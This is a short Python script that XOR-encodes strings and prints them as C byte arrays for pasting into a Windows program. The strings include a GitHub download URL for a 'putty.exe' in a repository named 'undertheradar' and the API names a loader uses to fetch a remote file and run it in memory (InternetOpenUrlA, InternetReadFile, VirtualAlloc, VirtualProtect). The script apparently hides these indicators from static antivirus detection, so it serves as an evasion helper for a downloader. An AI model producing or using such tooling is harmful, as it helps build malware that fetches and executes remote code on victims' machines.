def xor_encrypt(data, key):
    encrypted = []
    for ch in data.encode():
        encrypted.append(ch ^ key)
    return encrypted


key = 0x5A  # example XOR key

data = [
    "Mozilla/5.0",
    "https://github.com/g3tsyst3m/undertheradar/raw/refs/heads/main/putty.exe",
    "GetProcAddress",
    "LoadLibraryA",
    "InternetOpenA",
    "InternetOpenUrlA",
    "InternetReadFile",
    "InternetCloseHandle",
    "wininet.dll",
    "VirtualAlloc",
    "VirtualProtect",
]
for text in data:
    enc = xor_encrypt(text, key)

    # format as { 0x.., 0x.. };
    formatted = (
        f"char {text.lower()}[] = "
        + "{"
        + ", ".join(f"0x{b:02x}" for b in enc)
        + ", 0x00};"
    )
    print(formatted)
for text in data:
    print(f"decrypt({text.lower()});")
